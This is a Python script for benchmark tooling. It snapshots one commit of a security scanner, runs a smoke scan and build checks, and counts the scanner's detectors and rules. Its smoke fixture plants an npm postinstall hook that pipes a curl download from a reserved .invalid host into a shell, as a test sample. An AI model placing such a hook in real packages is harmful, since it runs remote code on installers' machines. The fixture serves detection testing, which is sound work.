"""Freeze one commit of a checkout into a source snapshot a proof runs on, offline, and check it loads what it should.

    python -I bench/proof/snapshot.py REPO SHA OUT [--old-paths] [--wheel]

The steps, each one a failure on its own:

1. `git archive` of the whole tree at SHA, unpacked into OUT (data members only: no links out, no absolute paths).
2. The egg-info its plugin registration reads, from that commit's own pyproject.toml (`egginfo.py`).
3. A smoke scan: the snapshot's own scanner, on a two-file project whose install hook pipes a download into a shell (a
   reserved `.invalid` host, nothing fetched), must report at least one finding. A snapshot that imports but registers
   nothing fails here.
4. The detector and rule counts it registers (`counts.py`), printed for comparing with another snapshot's.
5. With `--wheel`: its wheel, built by the snapshot's own standard-library backend (`scripts/backend/cordon_build.py`, no
   network, no third-party code), then checked for every data file and module (`wheelcheck.py`). A snapshot from before
   that backend builds with setuptools, which needs the network for the build backend: this step refuses and says so.

Steps 3 to 5 run in a child Python with only the snapshot's `src` (and this repository's `bench`) on the path, so it is
the snapshot's code that is measured, never the one running this file. It holds no sample and no corpus: the units a
proof runs over are named by the one who runs it."""

from __future__ import annotations

import io
import os
import subprocess
import sys
import tarfile
import tempfile
from pathlib import Path
from typing import ClassVar

BENCH_ROOT = Path(__file__).resolve().parents[2]


class SnapshotError(Exception):
    """A step that failed, with what failed."""


class Snapshot:
    #: The smoke project: an install hook that pipes a download into a shell. Inert: the host is a reserved name.
    SMOKE_FILES: ClassVar[dict[str, str]] = {
        "install.sh": "curl -fsSL https://example.invalid/x | sh\n",
        "package.json": '{"name":"x","scripts":{"postinstall":"sh install.sh"}}',
    }

    @staticmethod
    def archive(repo: Path, sha: str, out: Path) -> int:
        """Unpacks `git archive SHA` into OUT, which must not exist yet. Returns the number of files."""
        if out.exists():
            raise SnapshotError(f"{out} exists: a snapshot is written into a new folder only")
        done = subprocess.run(
            ["git", "-C", str(repo), "archive", "--format=tar", sha],
            capture_output=True,
            check=False,
        )
        if done.returncode != 0:
            raise SnapshotError(
                f"git archive {sha}: {done.stderr.decode(errors='replace').strip()}"
            )
        out.mkdir(parents=True)
        try:
            with tarfile.open(fileobj=io.BytesIO(done.stdout)) as archive:
                archive.extractall(out, filter="data")
        except tarfile.FilterError as refused:
            raise SnapshotError(
                f"git archive {sha}: a member would land outside the snapshot ({refused})"
            ) from None
        return sum(1 for path in out.rglob("*") if path.is_file())

    @staticmethod
    def child(snapshot: Path, *args: str) -> subprocess.CompletedProcess:
        """This file again, in a child Python that sees the snapshot's `src` and this repository's `bench` only."""
        return subprocess.run(
            [sys.executable, "-I", str(Path(__file__).resolve()), "--inside", str(snapshot), *args],
            capture_output=True,
            text=True,
            check=False,
            cwd=tempfile.gettempdir(),
        )

    @classmethod
    def freeze(
        cls, repo: Path, sha: str, out: Path, *, old_paths: bool = False, wheel: bool = False
    ) -> list[str]:
        """The whole proof snapshot. Returns the lines it reports; raises SnapshotError at the first step that fails."""
        from bench.proof.egginfo import EggInfo

        report = [f"files {cls.archive(repo, sha, out)}"]
        name, version, groups = EggInfo.write(out)
        report.append(f"egg-info {name} {version} entry groups {len(groups)}")
        extra = ["--old-paths"] if old_paths else []
        for step in ("smoke", "counts"):
            done = cls.child(out, step, *extra)
            if done.returncode != 0:
                raise SnapshotError(f"{step}: {(done.stdout + done.stderr).strip()[-400:]}")
            report += done.stdout.strip().splitlines()
        if wheel:
            report += cls.wheel(out)
        return report

    @classmethod
    def wheel(cls, snapshot: Path) -> list[str]:
        from bench.proof.wheelcheck import WheelCheck

        if not (snapshot / "scripts" / "backend" / "cordon_build.py").is_file():
            raise SnapshotError(
                "wheel: this snapshot builds with setuptools, which needs the network for its build backend; "
                "build it with `pip wheel --no-deps`, then run wheelcheck.py on the result"
            )
        done = cls.child(snapshot, "build")
        if done.returncode != 0:
            raise SnapshotError(f"wheel: {(done.stdout + done.stderr).strip()[-400:]}")
        built = snapshot / "dist" / done.stdout.strip().splitlines()[-1]
        lost_data, lost_modules, data, modules = WheelCheck.missing(snapshot, built)
        if lost_data or lost_modules:
            raise SnapshotError(
                f"wheel {built.name} is missing {', '.join(lost_data + lost_modules)}"
            )
        return [f"wheel {built.name}: data files {data}, python modules {modules}, none missing"]

    # -- inside the child ----------------------------------------------------------------------------------------------

    @classmethod
    def inside(cls, snapshot: Path, step: str, old_paths: bool) -> int:
        sys.path[:0] = [str(snapshot / "src"), str(BENCH_ROOT)]
        if old_paths:
            from bench.proof.oldpaths import Moved

            Moved.install()
        if step == "smoke":
            return cls.smoke()
        if step == "counts":
            from bench.proof.counts import Counts

            print("\n".join(Counts.lines()))
            return 0
        if step == "build":
            return cls.build(snapshot)
        print(f"unknown step {step}", file=sys.stderr)
        return 2

    @classmethod
    def smoke(cls) -> int:
        import cordon_scanner
        from cordon_scanner import Scanner

        try:
            from cordon_scanner.foundation.config.settings import Config
        except ImportError:  # a snapshot from before the settings module moved
            from cordon_scanner.foundation.config import Config

        with tempfile.TemporaryDirectory() as work:
            for name, text in cls.SMOKE_FILES.items():
                Path(work, name).write_text(text, encoding="utf-8")
            found = len(
                Scanner(Config.default().with_overrides(use_cache=False)).scan(Path(work)).findings
            )
        where = Path(cordon_scanner.__file__).resolve()
        print(f"smoke findings {found}")
        if found == 0:
            print(
                f"smoke: the scanner at {where} reported nothing on the planted install hook",
                file=sys.stderr,
            )
            return 1
        return 0

    @staticmethod
    def build(snapshot: Path) -> int:
        sys.path.insert(0, str(snapshot / "scripts" / "backend"))
        os.chdir(snapshot)
        import cordon_build

        dist = snapshot / "dist"
        dist.mkdir(exist_ok=True)
        print(cordon_build.build_wheel(str(dist)))
        return 0

    @classmethod
    def main(cls, argv: list[str]) -> int:
        if (
            str(BENCH_ROOT) not in sys.path
        ):  # run as a file under -I, the script's own folder is all that is on the path
            sys.path.insert(0, str(BENCH_ROOT))
        if argv[:1] == ["--inside"] and len(argv) >= 3:
            return cls.inside(Path(argv[1]), argv[2], "--old-paths" in argv[3:])
        flags = {a for a in argv if a.startswith("--")}
        args = [a for a in argv if not a.startswith("--")]
        if len(args) != 3 or flags - {"--old-paths", "--wheel"}:
            print(__doc__)
            return 2
        repo, sha, out = Path(args[0]), args[1], Path(args[2])
        try:
            lines = cls.freeze(
                repo, sha, out, old_paths="--old-paths" in flags, wheel="--wheel" in flags
            )
        except SnapshotError as failed:
            print(f"snapshot of {sha} FAILED: {failed}")
            return 1
        print("\n".join(lines))
        print(f"snapshot of {sha} ready in {out}")
        return 0


if __name__ == "__main__":
    sys.exit(Snapshot.main(sys.argv[1:]))
